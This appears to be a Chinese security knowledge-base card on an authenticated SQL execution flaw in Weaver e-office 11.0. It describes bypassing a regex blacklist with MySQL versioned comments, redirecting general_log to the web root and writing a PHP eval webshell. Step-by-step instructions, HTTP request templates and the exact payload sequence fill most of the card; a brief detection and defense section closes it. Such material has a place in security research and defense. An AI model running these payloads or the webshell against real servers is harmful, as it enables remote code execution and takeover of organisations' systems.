---
id: web-generic-sqli-eoffice-datasource-injectcheck-boundary-regex-versioned-comment-general-log
title: 泛微 e-office 后台数据源 SQL 执行点：injectCheck 边界正则被版本注释绕过，general_log 写 webshell
type: scenario
domain: web
path: web/generic/sqli
technique: eoffice-datasource-boundary-regex-bypass-general-log-webshell
tags:
- sqli
- weaver
- e-office
- waf-bypass
- regex-boundary
- versioned-comment
- general-log
- webshell
- authenticated
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
affected_versions: '11.0'
verification:
  verified_by: V1119
  verified_at: '2026-12-13T05:15:43+08:00'
  notes: 已通读全文并逐张核对 28/28 图片（01/05/12/20/24 读缩小版）：ExternalDatabaseController/Service 调用链、injectCheck 正则原文、/*!10440set global general_log=on*/ 与 SHOW VARIABLES 回显 ON、general_log_file 改到 web 目录、select PHP payload 落日志与 ceshi.php phpinfo 执行均与卡内一致；修正一处：源码截图中 test-sql 的 execute 分支会先 preg_replace 破坏 /* 与 */ 注释符，原卡把它当作本链等价入口并写进步骤7与PoC，已改为仅 get/sql-data 可用于版本注释 payload；版本按原文标题 11.0 设置；无比赛名与泄漏字段
url: /docs/web/generic/sqli/web-generic-sqli-eoffice-datasource-injectcheck-boundary-regex-versioned-comment-general-log/
draft: false
kb_aliases:
- 泛微 e-office SQL 执行
- injectCheck 绕过
- general_log 写 webshell
- /*!10440set global general_log*/
- SET 边界正则绕过
- external-database get sql-data
- test-sql handle execute
---

## 一句话结论

泛微 e-office 11.0 后台「报表管理→数据源管理→来自 SQL」的数据源预览接口会把用户 SQL 直接交给数据库执行，仅用 `injectCheck` 正则黑名单拦截 `insert/update/delete/union/into/SET/load_file/outfile`；该正则用 `(^|[^a-zA-Z0-9_])SET([^a-zA-Z0-9]|$)` 做关键字边界匹配，把 `SET` 写进 MySQL 版本注释（如 `/*!10440set global general_log=on*/`）让版本数字紧贴关键字即可同时满足"正则不匹配 + 数据库执行"；随后把 `general_log_file` 指到 Web 目录并 `SELECT` 一段 PHP 代码写入日志，访问该 PHP 即 getshell。

## 原理

- **注入点与调用链**：后台 `client/web/report/datasource/add` 新建"来自 SQL"的数据源后点"预览数据/验证 SQL"，前端把 SQL 编码后发给 `/eoffice/server/public/api/system/external-database/get/sql-data?database_id=&sql=...`；`ExternalDatabaseController::getExternalDatabasesDataBySql()` → `ExternalDatabaseService::getExternalDatabasesDataBySql()`，先按 `database_id` 取数据库连接，再调用 `injectCheck($sql)`，未命中黑名单就执行 SQL 并把结果集返回（响应 `data.list` 回显字段值，示例数据库为 MySQL 5.7.38）。另一入口 `/eoffice/server/public/api/api/test-sql` 接收 `{"sql":..., "handle":"execute"}`，`handle` 默认 `execute`、`examine` 时走 `EXPLAIN`，同样先过 `injectCheck`；但 execute 分支还会先用 preg_replace 把 SQL 里的 `/*`、`*/` 注释符删除/替换（源码截图），因此版本注释 payload 只能走 `get/sql-data` 预览入口，test-sql 仅能执行 `select user()` 一类不带注释的 SQL。
- **黑名单正则**：`/insert\s+|update\s+|delete\s+|union|into|(^|[^a-zA-Z0-9_])SET([^a-zA-Z0-9]|$)|load_file|outfile/i`。`SET` 一项要求前一个字符不是字母数字/下划线、后一个字符不是字母数字，其余关键字是普通子串匹配。
- **边界绕过**：把 `SET` 写成 `/*!10440set global general_log=on*/`——MySQL 的可执行注释 `/*! ... */` 会把内部内容当 SQL 执行，而正则看到的关键字是 `set`，它前面是版本数字 `0`（属于 `[a-zA-Z0-9_]`），不满足 `(^|[^a-zA-Z0-9_])`，因此整个表达式不匹配黑名单；文中也提到直接把 set 写成 `1set` 一类紧贴字母数字的形式同样能绕开边界。
- **general_log 写 webshell**：MySQL 的通用查询日志会把收到的查询原文写入 `general_log_file`。步骤：① `/*!10440set global general_log=on*/` 开启；② `SHOW VARIABLES LIKE 'general%'` 确认（返回 ON 与默认日志路径）；③ `/*!10440set global general_log_file='D:/.../www/ceshi.php'*/` 改到 Web 根下一个 .php；④ `select '<?php eval($_POST[123]);?>';` 让日志里出现 PHP 代码；⑤ 访问 `ceshi.php`，POST `123=phpinfo();` 即执行。
- **前提**：该数据源连接的数据库账号需具备修改全局变量（SUPER/SYSTEM_VARIABLES_ADMIN）与 FILE 相关能力，且 mysqld 对目标 Web 目录可写、数据库与 Web 同机；操作者需为后台已登录账号（请求带 Bearer Token）。
- **为什么黑名单不够**：正则只按子串/边界识别关键字，无法表达 SQL 语法；可执行注释、关键字紧贴合法字符、大小写/编码等都会让"词法可见性"与数据库解析产生差异。

## 触发条件

- 目标为泛微 e-office（示例 11.0），后台数据源管理功能可用，`get/sql-data` 接口可达（`api/test-sql` 的 execute 分支会先过滤注释符，仅能执行不带注释的普通 SQL）。
- 攻击者拥有后台账号（Bearer Token），或这些接口存在其他鉴权缺陷。
- 数据源所用数据库账号有修改 general_log 等全局变量的权限（常见为 root/高权限业务账号），且 `secure_file_priv`/目录权限不妨碍日志重定向。
- 已知 Web 根绝对路径，mysqld 对目标目录可写（同机部署）。

## 利用步骤

1. 登录后台，进入报表管理→数据源管理→新建→数据源类型选"来自 SQL"，填任意数据库连接（或不填，走系统数据源），在 SQL 语句中先执行 `select user();` 确认可控执行。
2. 抓"预览数据"请求，确认 `sql=` 参数为前端编码后的 SQL；后续可直接重放/改包。
3. 发送 `/*!10440set global general_log=on*/`，再用 `SHOW VARIABLES LIKE 'general%';` 确认 general_log=ON 与日志路径。
4. 发送 `/*!10440set global general_log_file='<web根>/shell.php'*/`，把日志指到 Web 目录。
5. 发送 `select '<?php eval($_POST[123]);?>';` 把 PHP 代码写入日志文件。
6. 访问 `http://target/shell.php`，POST `123=phpinfo();` 验证命令执行；后续可换更强 payload。
7. 本链必须走 `get/sql-data` 预览入口；`POST /eoffice/server/public/api/api/test-sql` 的 `handle=execute` 分支会先破坏 `/*`、`*/` 注释符，带版本注释的 payload 在该入口失效（仅能用它试跑 `select user()` 一类不带注释的 SQL）。

## PoC

```http
GET /eoffice/server/public/api/system/external-database/get/sql-data?database_id=&sql=<前端编码后的SQL> HTTP/1.1
Host: target:8010
Authorization: Bearer <后台token>
Referer: http://target:8010/eoffice/client/web/report/datasource/add
```

```text
# 依次作为 sql 内容
select user();
/*!10440set global general_log=on*/
SHOW VARIABLES LIKE 'general%';
/*!10440set global general_log_file='D:/webroot/ceshi.php'*/
select '<?php eval($_POST[123]);?>';
```

```http
# 注意：execute 分支会先删除/替换 /* 与 */ 注释符，该入口不能用于版本注释 payload
POST /eoffice/server/public/api/api/test-sql HTTP/1.1
Host: target:8010
Authorization: Bearer <后台token>
Content-Type: application/json

{"sql":"<前端编码后的SQL>","handle":"execute"}
```

说明：`sql` 字段在抓包中为前端编码后的字符串（由页面生成），实操通过页面"预览数据/验证 SQL"生成后改包最稳；本卡未复跑目标。

## 变体与关联

- 变体：`SET` 的边界绕过还可写成关键字紧贴字母数字（如 `1set`）或换用 `/*!50000set*/` 等任意版本号；其它关键字也可尝试同样的注释/紧贴手法。
- 变体：无法改 `general_log_file` 时退回 `INTO OUTFILE`/`DUMPFILE` 写马（依赖 FILE 权限与 secure_file_priv）。
- 关联：[[web-generic-sqli-mysql-outfile-general-log-webshell]]（general_log/INTO OUTFILE 写 webshell 的通用原理与前提）。
- 关联：[[web-generic-sqli-ai-waf-mysql-versioned-comment-bypass]]（MySQL 版本注释在 WAF 解析差异中的通用利用）。
- 关联：[[web-generic-sqli-weaver-eoffice10-im-socketio-loginuserid-union]]（同产品另一 SQL 注入入口）。
- 边界：general_log 方案需要高权限数据库账号；日志文件被 Web 解析的前提是后缀与目录可达；数据库与 Web 不同机时无法直接落马。

## 检测与防御

- 防御：后台的 SQL 执行功能不应直接执行任意 SQL；改为参数化查询/白名单视图，禁止多语句与 DDL/DCL；对 SQL 做语法级（AST）校验而非正则黑名单。
- 防御：数据源使用最小权限数据库账号（无 FILE/SUPER、只读业务库）；关闭 general_log 并禁止运行时修改；Web 目录与数据库数据目录分离、不可写。
- 检测：后台接口出现 `general_log`、`general_log_file`、可执行注释 `/*!` 等关键字；`sql-data`/`test-sql` 接口的高频/异常 SQL；Web 目录新增内容含 PHP 的 .php 日志文件。
